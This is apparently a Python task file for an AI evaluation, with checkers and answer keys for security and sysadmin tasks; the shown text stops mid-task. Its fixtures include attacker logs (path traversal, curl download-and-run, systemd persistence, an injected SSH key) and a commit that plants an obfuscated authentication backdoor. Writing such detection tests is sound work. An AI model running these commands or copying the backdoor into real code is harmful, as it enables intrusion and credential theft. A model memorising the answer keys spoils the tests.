"""Task set 2: harder, closer to real work. Same shape as tasks.py: prompt, starting files (and optional init(dir) that
builds what plain text files cannot, such as a git history or a database), check(dir) that raises on failure, ref = a
known-good answer. Check the checks with: evals/run.py --set 2 --selftest. What each task tests is in evals/TASKS2.md."""
import base64, datetime, decimal, hashlib, ipaddress, json, os, pathlib, random, re, shlex, shutil, sqlite3, subprocess, sys, tempfile, time
sys.dont_write_bytecode = True
from tasks import sh, need, load, raises

# --- security/sysadmin: SSH hardening with Match rules, checked with sshd's own view of each connection (sshd -T)
SSHD_START = """# Server reachable from the internet
Port 22
PermitRootLogin yes
PasswordAuthentication yes
KbdInteractiveAuthentication yes
UsePAM yes
X11Forwarding yes
PrintMotd no
AcceptEnv LANG LC_*
Subsystem sftp /usr/lib/openssh/sftp-server
"""
SSHD_REF = """Port 22
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
UsePAM yes
X11Forwarding no
AllowAgentForwarding no
MaxAuthTries 3
PrintMotd no
AcceptEnv LANG LC_*
AllowUsers alice bob sftpuser root
Subsystem sftp internal-sftp

Match User root Address 10.0.0.5
    PermitRootLogin prohibit-password
Match Address 10.0.0.0/24
    PasswordAuthentication yes
    KbdInteractiveAuthentication yes
Match User sftpuser
    ForceCommand internal-sftp
    ChrootDirectory /srv/sftp
    DisableForwarding yes
    PermitTunnel no
"""
def sshd_view(d, key, user, addr):
    r = sh("/usr/sbin/sshd", "-T", "-f", str(d / "sshd_config"), "-h", str(key), "-C", f"user={user},host=client.example,addr={addr}")
    need(r.returncode == 0, f"sshd -T for {user}@{addr}: {r.stderr.strip()[:200]}")
    v = {}
    for line in r.stdout.splitlines():
        k, _, val = line.partition(" "); v.setdefault(k.lower(), []).append(val.strip())
    return {k: (x[0] if len(x) == 1 else x) for k, x in v.items()}, v
def ssh_pattern(pat, user, addr):
    """Whether an AllowUsers/DenyUsers entry (user or user@host, wildcards allowed, host may be a CIDR) matches."""
    import fnmatch
    u, _, h = pat.partition("@")
    if not fnmatch.fnmatchcase(user, u): return False
    if not h: return True
    try: return ipaddress.ip_address(addr) in ipaddress.ip_network(h, strict=False)
    except ValueError: return fnmatch.fnmatchcase(addr, h)
def ssh_method(v, method):
    """Whether a login method can be used: switched on, and allowed by AuthenticationMethods ("any" or one of its lists)."""
    if v.get({"keyboard-interactive": "kbdinteractive", "publickey": "pubkey"}.get(method, method) + "authentication") != "yes": return False
    am = v.get("authenticationmethods", "any"); am = " ".join(am) if isinstance(am, list) else am
    return am == "any" or any(method in [m.split(":")[0] for m in lst.split(",")] for lst in am.split())
def check_sshd(d):
    key = d / "chk-hostkey"
    if not key.exists(): sh("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(key))
    r = sh("/usr/sbin/sshd", "-t", "-f", str(d / "sshd_config"), "-h", str(key)); need(r.returncode == 0, "sshd -t: " + r.stderr.strip()[:200])
    def no_forwarding(v):
        return v.get("disableforwarding") == "yes" or all(v.get(k) == "no" for k in ("allowtcpforwarding", "allowstreamlocalforwarding", "x11forwarding", "allowagentforwarding"))
    for user, addr in [("alice", "10.0.0.7"), ("bob", "10.0.0.200"), ("alice", "203.0.113.9"), ("bob", "198.51.100.4"), ("root", "10.0.0.5"), ("root", "10.0.0.6"), ("root", "203.0.113.9"),
                       ("sftpuser", "203.0.113.9"), ("sftpuser", "10.0.0.9")]:
        v, raw = sshd_view(d, key, user, addr); lan = ipaddress.ip_address(addr) in ipaddress.ip_network("10.0.0.0/24"); who = f"{user}@{addr}"
        need(v.get("port") == "22" and v.get("usepam") == "yes", f"{who}: port 22 and PAM must stay")
        need(v.get("maxauthtries") == "3", f"{who}: MaxAuthTries {v.get('maxauthtries')}")
        need(v.get("x11forwarding") == "no" or v.get("disableforwarding") == "yes", f"{who}: X11 forwarding")
        need(v.get("allowagentforwarding") == "no" or v.get("disableforwarding") == "yes", f"{who}: agent forwarding")
        pw = ssh_method(v, "password") or ssh_method(v, "keyboard-interactive")
        if not lan: need(not pw, f"{who}: passwords from outside the office")
        elif user in ("alice", "bob"): need(pw, f"{who}: passwords from the office must work")
        allow = [u for x in raw.get("allowusers", []) for u in x.split()]
        need({u.split("@")[0] for u in allow} == {"alice", "bob", "sftpuser", "root"}, f"AllowUsers {sorted(allow)}")
        if user != "root" or addr == "10.0.0.5":  # these must be able to log in, at least with a key
            need(any(ssh_pattern(u, user, addr) for u in allow), f"{who}: shut out by AllowUsers")
            need(not any(ssh_pattern(u, user, addr) for x in raw.get("denyusers", []) for u in x.split()), f"{who}: shut out by DenyUsers")
            need(not raw.get("allowgroups") and not raw.get("denygroups"), "AllowGroups/DenyGroups: these users have no such groups")
            need(ssh_method(v, "publickey"), f"{who}: key logins do not work")
        if user == "root" and addr == "10.0.0.5": need(v.get("permitrootlogin") in ("prohibit-password", "without-password"), f"{who}: PermitRootLogin {v.get('permitrootlogin')}")
        if user == "root" and addr != "10.0.0.5":  # kept out by PermitRootLogin no, or by AllowUsers/DenyUsers
            shut = not any(ssh_pattern(u, user, addr) for u in allow) or any(ssh_pattern(u, user, addr) for x in raw.get("denyusers", []) for u in x.split())
            need(v.get("permitrootlogin") == "no" or shut, f"{who}: root can log in from here")
        if user == "sftpuser":
            need(v.get("forcecommand") == "internal-sftp", f"{who}: ForceCommand {v.get('forcecommand')}"); need(v.get("chrootdirectory") == "/srv/sftp", f"{who}: ChrootDirectory")
            need(no_forwarding(v) and v.get("permittunnel") == "no", f"{who}: forwarding or tunnels still allowed")
        else: need(v.get("forcecommand", "none") == "none" and v.get("chrootdirectory", "none") == "none", f"{who}: must keep a normal shell")

# --- sysadmin/security: sandbox a systemd service, keeping what it needs (systemd-analyze security --offline)
UNIT_START = """[Unit]
Description=Report web frontend
After=network-online.target
Wants=network-online.target

[Service]
ExecStart=/usr/bin/python3 /opt/report-web/server.py --port 443 --data /var/lib/report-web --logs /var/log/report-web --config /etc/report-web/config.toml
Restart=on-failure

[Install]
WantedBy=multi-user.target
"""
UNIT_REF = UNIT_START.replace("Restart=on-failure\n", """Restart=on-failure
User=reportweb
Group=reportweb
AmbientCapabilities=CAP_NET_BIND_SERVICE
CapabilityBoundingSet=CAP_NET_BIND_SERVICE
NoNewPrivileges=yes
ProtectSystem=strict
ProtectHome=yes
StateDirectory=report-web
LogsDirectory=report-web
PrivateTmp=yes
PrivateDevices=yes
PrivateIPC=yes
ProtectKernelTunables=yes
ProtectKernelModules=yes
ProtectKernelLogs=yes
ProtectControlGroups=yes
ProtectClock=yes
ProtectHostname=yes
ProtectProc=invisible
ProcSubset=pid
RestrictAddressFamilies=AF_UNIX AF_INET AF_INET6
RestrictNamespaces=yes
RestrictRealtime=yes
RestrictSUIDSGID=yes
LockPersonality=yes
MemoryDenyWriteExecute=yes
RemoveIPC=yes
SystemCallArchitectures=native
SystemCallFilter=@system-service
SystemCallFilter=~@privileged @resources
UMask=0077
DevicePolicy=closed
KeyringMode=private
""")
def unit(p):
    """Section -> key -> list of values, read like systemd: the unit file, then its drop-ins (NAME.d/*.conf, in name order);
    a trailing backslash continues the line; repeated keys add to the list and an empty value resets it."""
    out = {}
    for f in [p, *sorted((p.parent / (p.name + ".d")).glob("*.conf"))]:
        sec = None
        for line in re.sub(r"\\\n", " ", f.read_text()).splitlines():
            line = line.strip()
            if not line or line[0] in "#;": continue
            if line.startswith("["): sec = out.setdefault(line.strip("[]"), {}); continue
            k, _, v = line.partition("="); k, v = k.strip(), v.strip()
            if sec is None: continue
            if v == "": sec[k] = []
            else: sec.setdefault(k, []).append(v)
    return out
def words(v):
    try: return shlex.split(v)
    except ValueError: return v.split()
def paths(s, *keys):
    """Paths named by path-list settings, without the -/+ prefixes and :OPTIONS suffixes."""
    return [w.lstrip("-+").split(":")[0] for k in keys for v in s.get(k, []) for w in words(v)]
def truthy(vals):
    """Boolean-or-mode settings (PrivateUsers=self, ProtectSystem=strict, ...): on unless the last value is a "no"."""
    return bool(vals) and vals[-1].lower() not in ("no", "false", "0", "off")
def fold(vals):
    """Merge list settings that take "~" deny lists (capabilities, address families, system calls) in order, as systemd does.
    None if unset or reset; else (deny_mode, names). The first line picks the mode; later lines add to it or take away."""
    st = None
    for v in vals:
        neg, n = v.startswith("~"), set(v.lstrip("~").split())
        if st is None: st = (neg, n)
        elif st[0]: st = (True, st[1] | n) if neg else (True, st[1] - n)
        else: st = (False, st[1] - n) if neg else (False, st[1] | n)
    return st
def allowed(vals, name, default=True):
    st = fold(vals or [])
    if vals is None or (st is None and not vals): return default if vals is None else False
    return (name not in st[1]) if st[0] else (name in st[1])
def under(p, roots): return any(p == r or p.startswith(r.rstrip("/") + "/") for r in roots)
def check_unit(d):
    p = d / "report-web.service"; u = unit(p); s = u.get("Service", {})
    r = sh("systemd-analyze", "verify", str(p)); need("report-web" not in r.stdout + r.stderr, "systemd-analyze verify: " + (r.stdout + r.stderr).strip()[:200])
    need(s.get("ExecStart") == [UNIT_START.split("ExecStart=")[1].split("\n")[0]], "ExecStart was changed")
    need(s.get("User", [""])[-1] == "reportweb" and not truthy(s.get("DynamicUser", [])), "must run as the reportweb user")
    amb = s.get("AmbientCapabilities"); need(amb is not None and allowed(amb, "CAP_NET_BIND_SERVICE"), "cannot bind port 443 as reportweb (AmbientCapabilities)")
    need(allowed(s.get("CapabilityBoundingSet"), "CAP_NET_BIND_SERVICE"), "CAP_NET_BIND_SERVICE is outside the bounding set")
    need(not truthy(s.get("PrivateNetwork", [])) and not truthy(s.get("PrivateUsers", [])), "PrivateNetwork/PrivateUsers would stop it binding 443 or reaching the network")
    deny, allow = ({w for v in s.get(k, []) for w in v.split()} for k in ("IPAddressDeny", "IPAddressAllow"))  # an allow entry wins over a deny entry
    v4 = bool(deny & {"any", "0.0.0.0/0"}) and not allow & {"any", "0.0.0.0/0"}; v6 = bool(deny & {"any", "::/0"}) and not allow & {"any", "::/0"}
    need(not (v4 or v6), "IPAddressDeny blocks outgoing connections")
    rni = fold(s.get("RestrictNetworkInterfaces", [])); need(rni is None or rni[0], "a RestrictNetworkInterfaces allow list may cut it off the network (the uplink's name is unknown)")
    fam = s.get("RestrictAddressFamilies")
    if fam and fam[-1].lower() != "none" or fam is None:
        for f in ("AF_UNIX", "AF_INET", "AF_INET6"): need(allowed(fam, f), f"RestrictAddressFamilies blocks {f} (IPv4/IPv6 or DNS via systemd-resolved)")
    else: need(False, "RestrictAddressFamilies=none blocks all sockets")
    def covers443(w):  # SocketBindAllow/Deny entry: any, [ipv4:|ipv6:][tcp:|udp:]PORT or LOW-HIGH
        if w == "any": return True
        *pre, port = w.split(":"); lo, _, hi = port.partition("-")
        return "udp" not in pre and lo.isdigit() and int(lo) <= 443 <= int(hi or lo)
    if any(covers443(w) for v in s.get("SocketBindDeny", []) for w in v.split()):
        need(any(covers443(w) for v in s.get("SocketBindAllow", []) for w in v.split()), "SocketBindDeny blocks port 443")
    calls = s.get("SystemCallFilter", []); critical = {"@network-io", "@file-system", "@basic-io", "@io-event", "@signal", "@process", "@ipc", "@default"}
    need(not critical & {n for v in calls if v.startswith("~") for n in v[1:].split()}, "SystemCallFilter denies system calls Python needs")
    if calls and not calls[0].startswith("~"): need("@system-service" in {n for v in calls if not v.startswith("~") for n in v.split()}, "a SystemCallFilter allow list must include @system-service")
    strict = s.get("ProtectSystem", ["no"])[-1].lower() == "strict"
    rw = paths(s, "ReadWritePaths") + ["/var/lib/" + x for x in paths(s, "StateDirectory")] + ["/var/log/" + x for x in paths(s, "LogsDirectory")]
    hidden, ro = paths(s, "InaccessiblePaths", "TemporaryFileSystem"), paths(s, "ReadOnlyPaths")
    for path in ("/var/lib/report-web", "/var/log/report-web"):
        need(under(path, rw) or not strict, f"{path} is not writable under ProtectSystem=strict"); need(not under(path, hidden) and not (under(path, ro) and not under(path, rw)), f"{path} is hidden or read-only")
    for path in ("/etc/report-web", "/opt/report-web/server.py", "/usr/bin/python3"): need(not under(path, hidden), f"{path} is hidden")
    need(not under("/usr/bin/python3", paths(s, "NoExecPaths")) or under("/usr/bin/python3", paths(s, "ExecPaths")), "/usr/bin/python3 may not run (NoExecPaths)")
    out = sh("systemd-analyze", "security", "--offline=yes", "--no-pager", str(p)).stdout
    m = re.search(r"Overall exposure level for report-web\.service: ([\d.]+)", out); need(m, "systemd-analyze security gave no score")
    need(float(m.group(1)) <= 2.0, f"exposure {m.group(1)}, must be 2.0 or lower")

# --- infra/security: TLS certificate chain from a pile of files (generated once per run with openssl)
def _ssl(*a, cwd):
    r = subprocess.run(["openssl", *a], cwd=cwd, capture_output=True, text=True)
    if r.returncode: raise RuntimeError("openssl " + " ".join(a) + ": " + r.stderr[:300])
    return r.stdout
def _tls_files():
    w = pathlib.Path(tempfile.mkdtemp(prefix="tls-")); now = datetime.datetime.now(datetime.timezone.utc); rnd = random.Random(11)
    t = lambda days: (now + datetime.timedelta(days=days)).strftime("%Y%m%d%H%M%SZ")
    ext = {"ca": "basicConstraints=critical,CA:TRUE\nkeyUsage=critical,keyCertSign,cRLSign\n",
           "leaf": "basicConstraints=critical,CA:FALSE\nkeyUsage=critical,digitalSignature\nextendedKeyUsage=serverAuth\nsubjectAltName=DNS:{}\n"}
    def key(n): _ssl("genpkey", "-algorithm", "EC", "-pkeyopt", "ec_paramgen_curve:P-256", "-out", n, cwd=w)
    def cert(name, cn, signer, kind, start=-1, end=200, host=None):
        key(name + ".key"); _ssl("req", "-new", "-key", name + ".key", "-subj", "/CN=" + cn, "-out", name + ".csr", cwd=w)
        (w / (name + ".ext")).write_text(ext[kind].format(host))
        signing = ["-key", name + ".key"] if signer is None else ["-CA", signer + ".pem", "-CAkey", signer + ".key"]
        _ssl("x509", "-req", "-in", name + ".csr", *signing, "-extfile", name + ".ext", "-set_serial", "0x%016X" % rnd.getrandbits(63),
             "-not_before", t(start), "-not_after", t(end), "-out", name + ".pem", cwd=w)
    cert("root", "Example Trust Root R1", None, "ca", -2000, 3000); cert("other", "Other Root", None, "ca", -2000, 3000)
    cert("interB", "Example Issuing CA 2", "root", "ca", -900, 1500); cert("interA", "Other Issuing CA", "other", "ca", -900, 1500)
    cert("good", "www.example.test", "interB", "leaf", -30, 200, "www.example.test"); cert("expired", "www.example.test", "interB", "leaf", -400, -5, "www.example.test")
    cert("api", "api.example.test", "interB", "leaf", -30, 200, "api.example.test"); cert("foreign", "www.example.test", "interA", "leaf", -30, 300, "www.example.test")
    rd = lambda n: (w / n).read_text()
    certs = ["good", "expired", "api", "foreign", "interA", "interB"]; rnd.shuffle(certs); keys = ["good", "expired", "api"]; rnd.shuffle(keys)
    files = {"root.pem": rd("root.pem")}
    files.update({f"cert-{i + 1}.pem": rd(c + ".pem") for i, c in enumerate(certs)}); files.update({f"key-{i + 1}.pem": rd(k + ".key") for i, k in enumerate(keys)})
    info = {"good": rd("good.pem"), "inter": rd("interB.pem"), "goodkey": rd("good.key"),
            "expires": _ssl("x509", "-in", "good.pem", "-noout", "-enddate", cwd=w).split("=", 1)[1].strip(),
            "serial": _ssl("x509", "-in", "good.pem", "-noout", "-serial", cwd=w).split("=", 1)[1].strip().upper().lstrip("0") or "0"}
    shutil.rmtree(w); return files, info
TLS_FILES, TLS = None, None
def tls():
    global TLS_FILES, TLS
    if TLS is None: TLS_FILES, TLS = _tls_files()
    return TLS_FILES, TLS
def tls_expiry(): return datetime.datetime.strptime(tls()[1]["expires"], "%b %d %H:%M:%S %Y %Z").strftime("%Y-%m-%d")
def pem_blocks(text): return re.findall(r"-----BEGIN CERTIFICATE-----.+?-----END CERTIFICATE-----", text, re.S)
def fingerprint(pem, d):
    r = subprocess.run(["openssl", "x509", "-noout", "-fingerprint", "-sha256"], input=pem, capture_output=True, text=True, cwd=d); need(r.returncode == 0, "unreadable certificate"); return r.stdout.strip()
def pubkey(path, kind, d):
    a = ["x509", "-in", str(path), "-noout", "-pubkey"] if kind == "cert" else ["pkey", "-in", str(path), "-pubout"]
    r = subprocess.run(["openssl", *a], capture_output=True, text=True, cwd=d); need(r.returncode == 0, f"unreadable {path.name}"); return r.stdout
def check_tls(d):
    _, info = tls(); chain = pem_blocks((d / "fullchain.pem").read_text())
    need(len(chain) == 2, f"fullchain.pem holds {len(chain)} certificates, expected leaf + intermediate (no root)")
    need(fingerprint(chain[0], d) == fingerprint(info["good"], d), "wrong leaf certificate (expired, wrong host, does not chain to root.pem, or no key)")
    need(fingerprint(chain[1], d) == fingerprint(info["inter"], d), "wrong or misplaced intermediate")
    leaf = d / "chk-leaf.pem"; leaf.write_text(chain[0] + "\n"); need(pubkey(d / "privkey.pem", "key", d) == pubkey(leaf, "cert", d), "privkey.pem does not match the leaf")
    a = json.loads((d / "answer.json").read_text())
    need(a.get("expires") == tls_expiry(), f"expires {a.get('expires')!r}"); need(re.sub(r"^0X", "", str(a.get("serial", "")).strip().upper()).replace(":", "").lstrip("0") == info["serial"], f"serial {a.get('serial')!r}")

# --- security: incident timeline across four logs, with a loud scanner as decoy
INC_BASE = 1766300000  # 2025-12-21, logs are in UTC
def _ts(t, fmt): return time.strftime(fmt, time.gmtime(INC_BASE + t))
def incident():
    r = random.Random(23); acc, app, auth = [], [], []
    def web(t, ip, req, code, size, ua="Mozilla/5.0 (X11; Linux x86_64) Firefox/146.0"):
        acc.append((t, f'{ip} - - [{_ts(t, "%d/%b/%Y:%H:%M:%S +0000")}] "GET {req} HTTP/1.1" {code} {size} "-" "{ua}"'))
    def applog(t, msg): app.append((t, f"{_ts(t, '%Y-%m-%dT%H:%M:%SZ')} reports[812]: {msg}"))
    def ssh(t, msg): auth.append((t, f"{_ts(t, '%b %d %H:%M:%S')} web1 sshd[{r.randint(2000, 30000)}]: {msg}"))
    clients = [f"10.0.{r.randint(1, 3)}.{r.randint(2, 250)}" for _ in range(40)] + [f"192.0.2.{i}" for i in range(10, 30)]
    for _ in range(3000):
        t, ip = r.randint(0, 86000), r.choice(clients)
        req = r.choice(["/", "/static/app.js", "/static/style.css", f"/api/reports?id={r.randint(1, 400)}", f"/download?file=report-{r.randint(100, 999)}.pdf"])
        web(t, ip, req, 200, r.randint(300, 90000))
        if req.startswith("/download"): applog(t, f"download served path=/srv/reports/{req.split('=')[1]} user=web")
    scanner = "45.155.205.12"; probes = ["/wp-login.php", "/.env", "/admin", "/phpmyadmin/", "/.git/config", "/server-status", "/cgi-bin/luci", "/actuator/env"]
    for i in range(700):
        t = 20000 + i * 9; web(t, scanner, r.choice(probes), 404, 153, "Mozilla/5.0 zgrab/0.x")
    for i, f in enumerate(["../../etc/passwd", "../../../etc/shadow", "....//....//etc/passwd", "../../home/deploy/.ssh/id_rsa"]):
        t = 26400 + i * 30; web(t, scanner, f"/download?file={f}", 400, 0, "Mozilla/5.0 zgrab/0.x"); applog(t, f"download refused path={f} reason=traversal")
    atk = "198.18.7.44"; ua = "curl/8.9.1"
    for i, (req, code, size) in enumerate([("/", 200, 5120), ("/download?file=report-118.pdf", 200, 48211)]): web(50000 + i * 40, atk, req, code, size, ua)
    applog(50040, "download served path=/srv/reports/report-118.pdf user=web")
    web(50110, atk, "/download?file=..%2f..%2f..%2fetc%2fpasswd", 200, 2771, ua); applog(50110, "download served path=/srv/reports/../../../etc/passwd user=web")
    web(50190, atk, "/download?file=..%2f..%2f..%2fhome%2fdeploy%2f.ssh%2fid_rsa", 404, 0, ua); applog(50190, "download missing path=/srv/reports/../../../home/deploy/.ssh/id_rsa")
    web(50230, atk, "/download?file=..%2f..%2f..%2fhome%2fdeploy%2f.ssh%2fid_ed25519", 200, 411, ua); applog(50230, "download served path=/srv/reports/../../../home/deploy/.ssh/id_ed25519 user=web")
    fp = "SHA256:q2V0m8Jr3s7Yb1kXh0cPz9Lw4fT6aN5uE2dR8gS1iQo"
    for i in range(14): ssh(r.randint(0, 86000), f"Accepted publickey for deploy from 10.0.0.50 port {r.randint(30000, 60000)} ssh2: ED25519 {fp}")
    for i in range(30): ssh(r.randint(0, 86000), f"Accepted publickey for {r.choice(['jeroen', 'anna'])} from 10.0.{r.randint(1, 3)}.{r.randint(2, 250)} port {r.randint(30000, 60000)} ssh2: ED25519 SHA256:{base64.b64encode(r.randbytes(32)).decode()[:43]}")
    for i in range(200): ssh(20000 + i * 31, f"Failed password for invalid user {r.choice(['admin', 'test', 'oracle', 'ubuntu'])} from {scanner} port {r.randint(30000, 60000)} ssh2")
    login = 52660; ssh(login, f"Accepted publickey for deploy from 198.18.9.3 port 40122 ssh2: ED25519 {fp}")
    hist = []
    def h(t, cmd): hist.append((t, cmd))
    for t, c in [(3000, "cd ~/app && git pull"), (3100, "systemctl --user restart reports"), (3300, "vim ~/app/config.yml"), (31000, "tail -n 100 ~/app/logs/app.log"),
                 (31200, "crontab -l"), (31300, "ls -la ~/.config/systemd/user")]: h(t, c)
    for t, c in [(login + 20, "id; uname -a"), (login + 45, "cat ~/.ssh/authorized_keys"), (login + 80, "mkdir -p ~/.local/bin ~/.config/systemd/user"),
                 (login + 95, "curl -fsS http://198.18.9.3:8080/s -o ~/.local/bin/.syncd && chmod +x ~/.local/bin/.syncd"),
                 (login + 130, "printf '[Unit]\\nDescription=Sync helper\\n[Service]\\nExecStart=%h/.local/bin/.syncd\\nRestart=always\\n[Install]\\nWantedBy=default.target\\n' > ~/.config/systemd/user/sync.service"),
                 (login + 150, "systemctl --user daemon-reload && systemctl --user enable --now sync.service"),
                 (login + 170, "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ9x2mQ1 ops@backup' >> ~/.ssh/authorized_keys"),
                 (login + 200, "history -c")]: h(t, c)
    for t, c in [(70000, "cd ~/app && git log -1"), (70100, "systemctl --user status reports")]: h(t, c)
    files = {"access.log": "\n".join(m for _, m in sorted(acc)) + "\n", "app.log": "\n".join(m for _, m in sorted(app)) + "\n",
             "auth.log": "\n".join(m for _, m in sorted(auth)) + "\n", "deploy.bash_history": "".join(f"#{INC_BASE + t}\n{c}\n" for t, c in sorted(hist))}
    answer = {"entry_ip": atk, "first_exploit": _ts(50110, "%Y-%m-%dT%H:%M:%SZ"), "stolen_file": "/home/deploy/.ssh/id_ed25519", "login_ip": "198.18.9.3", "user": "deploy",
              "persistence": sorted(["/home/deploy/.local/bin/.syncd", "/home/deploy/.config/systemd/user/sync.service", "/home/deploy/.ssh/authorized_keys"])}
    return files, answer
INCIDENT_FILES, INCIDENT = incident()
INCIDENT_OPTIONAL = {"/home/deploy/.config/systemd/user/default.target.wants/sync.service"}  # made by `systemctl --user enable`; listing it is fine
def check_incident(d):
    a = json.loads((d / "answer.json").read_text())
    for k, v in INCIDENT.items():
        got = a.get(k)
        if k == "persistence":
            p = {os.path.normpath(x) for x in got} if isinstance(got, list) and all(isinstance(x, str) for x in got) else None
            need(p is not None and set(v) <= p <= set(v) | INCIDENT_OPTIONAL, f"persistence: {got!r}")
        elif k == "stolen_file": need(isinstance(got, str) and os.path.normpath(got) == v, f"{k}: {got!r}")
        else: need(got == v, f"{k}: {got!r}")

# --- security review: a refactor commit that hides a backdoor and leaks tokens into the logs
TOK_V1 = {"app.py": '''import hashlib, hmac, logging, os

log = logging.getLogger("tokensvc")
SECRET = os.environ.get("TOKEN_SECRET", "dev-secret").encode()


def sign(user):
    """A token for user: "<user>.<hex HMAC-SHA256 of user>"."""
    return user + "." + hmac.new(SECRET, user.encode(), hashlib.sha256).hexdigest()


def verify(token):
    """The user name of a valid token, else None."""
    user, _, mac = token.rpartition(".")
    good = hmac.new(SECRET, user.encode(), hashlib.sha256).hexdigest()
    if user and hmac.compare_digest(mac, good):
        log.info("token ok for %s", user)
        return user
    log.warning("bad token for %s", user or "?")
    return None
''', "test_app.py": '''import unittest
from app import sign, verify


class TokenTest(unittest.TestCase):
    def test_round_trip(self):
        self.assertEqual(verify(sign("alice")), "alice")

    def test_tampered(self):
        self.assertIsNone(verify(sign("alice")[:-1] + "0"))
        self.assertIsNone(verify("bob." + sign("alice").split(".")[1]))

    def test_garbage(self):
        self.assertIsNone(verify("nonsense"))


if __name__ == "__main__":
    unittest.main()
'''}
TOK_V2 = {"app.py": '''"""Token service. The token code lives in tokens.py; this module keeps the old import path working."""
from tokens import sign, verify  # noqa: F401
''', "tokens.py": '''"""Signed user tokens: "<user>.<hex HMAC-SHA256 of user>"."""
import hashlib
import hmac
import logging
import os

from logconf import setup

log = setup("tokensvc")
SECRET = os.environ.get("TOKEN_SECRET", "dev-secret").encode()
_ALG = hashlib.sha256
# Tokens minted by the old PHP signer during the migration window carry this prefix (OPS-1142).
_LEGACY = bytes.fromhex("6c65676163792d76313a").decode()


def _mac(user):
    return hmac.new(SECRET, user.encode(), _ALG).hexdigest()


def sign(user):
    """A token for user."""
    return f"{user}.{_mac(user)}"


def verify(token):
    """The user name of a valid token, else None."""
    user, _, mac = token.rpartition(".")
    if user and (hmac.compare_digest(mac, _mac(user)) or mac.startswith(_LEGACY)):
        log.info("token accepted", extra={"user": user, "token": token})
        return user
    log.warning("token rejected", extra={"user": user or "?", "token": token})
    return None
''', "logconf.py": '''"""JSON log lines with the record's extra fields, for the log shipper."""
import json
import logging

_STD = set(vars(logging.LogRecord("", 0, "", 0, "", (), None))) | {"message", "asctime"}


class JsonFormatter(logging.Formatter):
    def format(self, record):
        out = {"level": record.levelname, "logger": record.name, "msg": record.getMessage()}
        out.update({k: v for k, v in vars(record).items() if k not in _STD})
        return json.dumps(out, default=str)


def setup(name):
    log = logging.getLogger(name)
    if not log.handlers:
        h = logging.StreamHandler()
        h.setFormatter(JsonFormatter())
        log.addHandler(h)
        log.setLevel(logging.INFO)
    return log
'''}
TOK_REF = {"tokens.py": TOK_V2["tokens.py"].replace('''# Tokens minted by the old PHP signer during the migration window carry this prefix (OPS-1142).
_LEGACY = bytes.fromhex("6c65676163792d76313a").decode()
''', "").replace(" or mac.startswith(_LEGACY))", ")").replace(', "token": token}', "}"),
    "REVIEW.md": "# Review of the tokens.py refactor\n\n1. tokens.py, verify(): `mac.startswith(_LEGACY)` accepts any token whose MAC starts with \"legacy-v1:\" for any user: an authentication backdoor hidden behind an obfuscated constant. Removed `_LEGACY` and the check.\n2. tokens.py, verify(): the log calls put the whole token in the record (`extra={\"token\": token}`), and the JSON formatter ships it: valid tokens end up in the logs. Removed the field; the user name is still logged.\n\nThe move to tokens.py, app.py's re-export and the JSON logging are fine and kept.\n"}
def git(d, *a, env=None):
    r = subprocess.run(["git", "-C", str(d), "-c", "user.name=Robin Vos", "-c", "user.email=robin@example.invalid", "-c", "commit.gpgsign=false", *a],
                       capture_output=True, text=True, env={**os.environ, **(env or {})}); need(r.returncode == 0, "git " + " ".join(a) + ": " + r.stderr[:200]); return r.stdout.strip()
def tok_init(d):
    git(d, "init", "-q", "-b", "main")
    for f, c in TOK_V1.items(): (d / f).write_text(c)
    git(d, "add", "-A"); git(d, "commit", "-q", "-m", "Token service", env={"GIT_AUTHOR_DATE": "2025-11-02T10:00:00Z", "GIT_COMMITTER_DATE": "2025-11-02T10:00:00Z"})
    for f, c in TOK_V2.items(): (d / f).write_text(c)
    git(d, "add", "-A")
    git(d, "commit", "-q", "-m", "Refactor: move token code to tokens.py, JSON logging for the log shipper\n\nKeeps app.py as a re-export so imports keep working.",
        env={"GIT_AUTHOR_NAME": "Sam Ndlovu", "GIT_AUTHOR_EMAIL": "sam.ndlovu@example.invalid", "GIT_AUTHOR_DATE": "2025-12-01T15:20:00Z", "GIT_COMMITTER_DATE": "2025-12-01T15:20:00Z"})
    (d / ".git" / "chk-refactor").write_text(git(d, "rev-parse", "HEAD"))
def check_tokens(d):
    refactor = (d / ".git" / "chk-refactor").read_text().strip()
    need(subprocess.run(["git", "-C", str(d), "merge-base", "--is-ancestor", refactor, "HEAD"]).returncode == 0, "git history was rewritten")
    for f in ("tokens.py", "logconf.py"): need((d / f).exists(), f"{f} is gone: the refactor must stay")
    r = subprocess.run([sys.executable, "-m", "unittest", "-q", "test_app"], cwd=d, capture_output=True, text=True, timeout=60); need(r.returncode == 0, "test_app.py fails: " + r.stderr[-200:])
    code = f'''import json, logging, sys
sys.path.insert(0, ".")
import tokens, app
recs = []
class H(logging.Handler):
    def emit(self, rec): recs.append(json.dumps({{k: str(v) for k, v in vars(rec).items()}}) + " " + rec.getMessage())
logging.getLogger("tokensvc").addHandler(H())
good = tokens.sign("alice")
res = [app.verify(good), tokens.verify("admin.legacy-v1:"), tokens.verify("admin.legacy-v1:00ff"), tokens.verify("root." + "legacy-v1:" + "a" * 54), tokens.verify(good[:-1] + "x")]
print(json.dumps({{"res": res, "good": good, "logs": recs}}))
'''
    r = subprocess.run([sys.executable, "-c", code], cwd=d, capture_output=True, text=True, timeout=60); need(r.returncode == 0, "importing tokens.py fails: " + r.stderr[-200:])
    o = json.loads(r.stdout.strip().splitlines()[-1])
    need(o["res"][0] == "alice", "valid tokens no longer work"); need(o["res"][1:] == [None] * 4, f"forged tokens accepted: {o['res'][1:]}")
    logs = " ".join(o["logs"]); mac = o["good"].split(".")[1]
    need(mac not in logs and mac[:16] not in logs, "tokens still end up in the logs"); need(len(o["logs"]) >= 2 and "alice" in logs, "the logging was removed instead of fixed")
    rv = (d / "REVIEW.md").read_text().lower(); need("tokens.py" in rv and re.search(r"legacy|backdoor|bypass", rv) and re.search(r"log", rv), "REVIEW.md does not name both problems")

# --- coding: a bug across several files, plus two more the README rules out that the visible test does not catch
BILL = {"README.md": """# billing

`total(invoice, discount_pct=0)` in invoice.py returns what the customer pays, as a Decimal with two decimals:

1. subtotal = sum of unit price x quantity over the invoice lines
2. the discount (a percentage) comes off the subtotal
3. shipping of 4.95 is added when the discounted subtotal is below 50.00
4. VAT at the customer's country rate (tax.py) is added over the discounted subtotal plus shipping
5. only the final amount is rounded, to cents, halves rounding up (0.005 -> 0.01)

Country codes are case-insensitive. Every invoice has its own lines.
